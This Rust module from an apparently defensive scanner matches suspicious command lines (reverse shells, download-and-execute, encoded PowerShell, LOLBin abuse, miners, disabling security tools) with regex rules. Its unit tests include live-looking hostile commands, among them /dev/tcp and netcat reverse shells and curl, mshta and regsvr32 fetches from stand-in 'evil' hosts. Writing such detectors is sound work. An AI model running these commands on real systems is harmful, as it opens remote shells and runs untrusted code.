//! Heuristics for suspicious command lines.
//!
//! Used for persistence entries (cron, services, Run keys …) and for the
//! command lines of running processes. Each pattern carries a severity and a
//! human readable reason. Patterns are intentionally conservative but will
//! still produce false positives for unusual administration scripts – every
//! finding states the pattern that matched so it can be judged quickly.

use std::sync::OnceLock;

use grabsec_core::Severity;
use regex::Regex;

pub struct Pattern {
    pub id: &'static str,
    pub severity: Severity,
    pub reason: &'static str,
    regex: Regex,
}

const RAW: &[(&str, Severity, &str, &str)] = &[
    (
        "download-pipe-shell",
        Severity::High,
        r"(?i)\b(curl|wget|fetch)\b[^|;&]*\|\s*(sudo\s+)?(ba|da|z|k)?sh\b",
        "downloads content from the network and pipes it directly into a shell",
    ),
    (
        "dev-tcp",
        Severity::High,
        r"/dev/(tcp|udp)/[^/\s]+/\d+",
        "uses bash /dev/tcp redirection, typical for reverse shells",
    ),
    (
        "netcat-exec",
        Severity::High,
        r"(?i)\b(nc|ncat|netcat)\b[^|;]*\s-(e|c)\s",
        "netcat with -e/-c executes a program for a network peer (bind/reverse shell)",
    ),
    (
        "interp-socket",
        Severity::High,
        r"(?i)\b(python[0-9.]*|perl|ruby|php)\b\s+-[a-z]*[ce]\b.*\b(socket|fsockopen|TCPSocket)\b",
        "inline interpreter code opening a network socket (reverse shell pattern)",
    ),
    (
        "base64-exec",
        Severity::High,
        r"(?i)base64\s+(-d|--decode|-D)\b.*\|\s*(ba|da|z)?sh\b|echo\s+[A-Za-z0-9+/=]{40,}\s*\|\s*base64",
        "decodes an embedded base64 payload and executes it (obfuscation)",
    ),
    (
        "base64-decode",
        Severity::Medium,
        r"(?i)base64\s+(-d|--decode|-D)\b",
        "decodes base64 data, frequently used to hide payloads",
    ),
    (
        "tmp-exec",
        Severity::Medium,
        r"(^|[\s;&|'=(])(/tmp|/var/tmp|/dev/shm|/run/shm)/",
        "references an executable or script in a world-writable temporary directory",
    ),
    (
        "hidden-path",
        Severity::Low,
        r"(^|[\s;&|'=(])/[^\s]*/\.[A-Za-z0-9_\-]{1,}[^\s/]*(\s|$)",
        "references a hidden (dot) file outside of normal configuration paths",
    ),
    (
        "chattr-immutable",
        Severity::Medium,
        r"\bchattr\s+[+-]i\b",
        "changes the immutable attribute, used by malware to protect its files",
    ),
    (
        "history-wipe",
        Severity::Low,
        r"(?i)(history\s+-c|unset\s+HISTFILE|HISTFILE=/dev/null)",
        "disables or wipes shell history (anti-forensics)",
    ),
    (
        "security-disable",
        Severity::High,
        r"(?i)(setenforce\s+0|systemctl\s+(stop|disable)\s+(apparmor|firewalld|auditd)|ufw\s+disable|Set-MpPreference\s+-Disable)",
        "disables a security mechanism (SELinux, AppArmor, firewall, audit, Defender)",
    ),
    (
        "miner",
        Severity::High,
        r"(?i)(stratum\+(tcp|ssl)://|\bxmrig\b|--donate-level|\bminerd\b|cryptonight)",
        "crypto-currency miner indicators",
    ),
    (
        "ps-encoded",
        Severity::High,
        r"(?i)\b(powershell|pwsh)(\.exe)?\b.*\s-(e|ec|en|enc|enco|encodedcommand)\s+[A-Za-z0-9+/=]{20,}",
        "PowerShell with an encoded (hidden) command",
    ),
    (
        "ps-download",
        Severity::High,
        r"(?i)(DownloadString|DownloadFile|DownloadData|Invoke-WebRequest|\biwr\b|\birm\b|Start-BitsTransfer|Net\.WebClient)",
        "PowerShell downloads content from the network",
    ),
    (
        "ps-hidden",
        Severity::Medium,
        r"(?i)-(w|win|window|windowstyle)\s+hidden",
        "starts PowerShell with a hidden window",
    ),
    (
        "lolbin",
        Severity::High,
        r"(?i)(mshta(\.exe)?\s+(https?:|javascript:|vbscript:)|regsvr32(\.exe)?\s+.*/i:\s*https?:|rundll32(\.exe)?\s+.*javascript:|certutil(\.exe)?\s+.*-urlcache|bitsadmin(\.exe)?\s+/transfer)",
        "abuses a signed Windows binary (LOLBin) to download or execute remote code",
    ),
    (
        "win-temp-exec",
        Severity::Medium,
        r"(?i)(\\AppData\\Local\\Temp\\|\\Windows\\Temp\\|\\Users\\Public\\|%TEMP%|\\ProgramData\\[^\\]+\.(exe|dll|bat|ps1|vbs|js))",
        "executes from a user-writable or temporary Windows directory",
    ),
    (
        "script-host",
        Severity::Low,
        r"(?i)\b(wscript|cscript)(\.exe)?\b.*\.(vbs|js|jse|vbe|wsf)\b",
        "runs a script through Windows Script Host, common for malicious droppers",
    ),
];

pub fn patterns() -> &'static [Pattern] {
    static P: OnceLock<Vec<Pattern>> = OnceLock::new();
    P.get_or_init(|| {
        RAW.iter()
            .map(|(id, sev, re, reason)| Pattern {
                id,
                severity: *sev,
                reason,
                regex: Regex::new(re).expect("built-in pattern must compile"),
            })
            .collect()
    })
}

/// All patterns matching `cmd`. When a specific pattern implies a generic
/// one (e.g. base64-exec ⊃ base64-decode), only the specific one is kept.
pub fn assess(cmd: &str) -> Vec<&'static Pattern> {
    let mut hits: Vec<&Pattern> = patterns().iter().filter(|p| p.regex.is_match(cmd)).collect();
    if hits.iter().any(|p| p.id == "base64-exec") {
        hits.retain(|p| p.id != "base64-decode");
    }
    hits
}

/// Patterns that only make sense for persisted commands. For process
/// command lines, arguments like `vim /tmp/notes` are normal; execution from
/// temp directories is checked separately via the executable path.
pub const PERSISTENCE_ONLY: &[&str] = &["tmp-exec", "hidden-path", "win-temp-exec"];

/// Like [`assess`] but for command lines of running processes.
pub fn assess_process(cmd: &str) -> Vec<&'static Pattern> {
    let mut hits = assess(cmd);
    hits.retain(|p| !PERSISTENCE_ONLY.contains(&p.id));
    hits
}

/// Highest severity among the hits.
pub fn max_severity(hits: &[&Pattern]) -> Option<Severity> {
    hits.iter().map(|p| p.severity).max()
}

/// "id: reason; id: reason"
pub fn describe(hits: &[&Pattern]) -> String {
    hits.iter().map(|p| format!("{} ({})", p.reason, p.id)).collect::<Vec<_>>().join("; ")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(cmd: &str) -> Vec<&'static str> {
        assess(cmd).iter().map(|p| p.id).collect()
    }

    #[test]
    fn detects_malicious_commands() {
        assert!(ids("curl -fsSL http://1.2.3.4/x.sh | bash").contains(&"download-pipe-shell"));
        assert!(ids("wget -q -O- http://evil/a|sh").contains(&"download-pipe-shell"));
        assert!(ids("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1").contains(&"dev-tcp"));
        assert!(ids("nc -e /bin/sh 10.0.0.1 4444").contains(&"netcat-exec"));
        assert!(ids("python3 -c 'import socket,os;s=socket.socket()'").contains(&"interp-socket"));
        assert_eq!(ids("echo ZWNobyBoZWxsbwo= | base64 -d | sh"), vec!["base64-exec"]);
        assert!(ids("/tmp/.x/kworker -c conf").contains(&"tmp-exec"));
        assert!(ids("./xmrig --donate-level 1").contains(&"miner"));
        assert!(
            ids("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA").contains(&"ps-encoded")
        );
        assert!(ids("powershell IEX (New-Object Net.WebClient).DownloadString('http://x')").contains(&"ps-download"));
        assert!(ids("mshta.exe https://evil/x.hta").contains(&"lolbin"));
        assert!(ids("regsvr32 /s /n /u /i:http://evil/x.sct scrobj.dll").contains(&"lolbin"));
        assert!(ids(r"C:\Users\bob\AppData\Local\Temp\upd.exe /silent").contains(&"win-temp-exec"));
        assert!(ids("setenforce 0").contains(&"security-disable"));
    }

    #[test]
    fn ignores_benign_commands() {
        for c in [
            "cd / && run-parts --report /etc/cron.hourly",
            "/usr/sbin/sshd -D",
            "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }",
            "/usr/lib/systemd/systemd-networkd",
            r#""C:\Program Files\Windows Defender\MSASCuiL.exe""#,
            r"%SystemRoot%\system32\svchost.exe -k netsvcs -p",
            "[ -f /etc/bash_completion ] && . /etc/bash_completion",
            "curl -o /var/lib/app/data.json https://example.org/data.json",
        ] {
            assert!(ids(c).is_empty(), "false positive for {c}: {:?}", ids(c));
        }
    }

    #[test]
    fn process_context_ignores_path_arguments() {
        assert!(assess_process("vim /tmp/notes.txt").is_empty());
        assert!(!assess_process("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1").is_empty());
    }

    #[test]
    fn severity_aggregation() {
        let hits = assess("curl http://x | sh; chattr +i /etc/x");
        assert_eq!(max_severity(&hits), Some(Severity::High));
        assert!(describe(&hits).contains("download-pipe-shell"));
        assert_eq!(max_severity(&[]), None);
    }
}
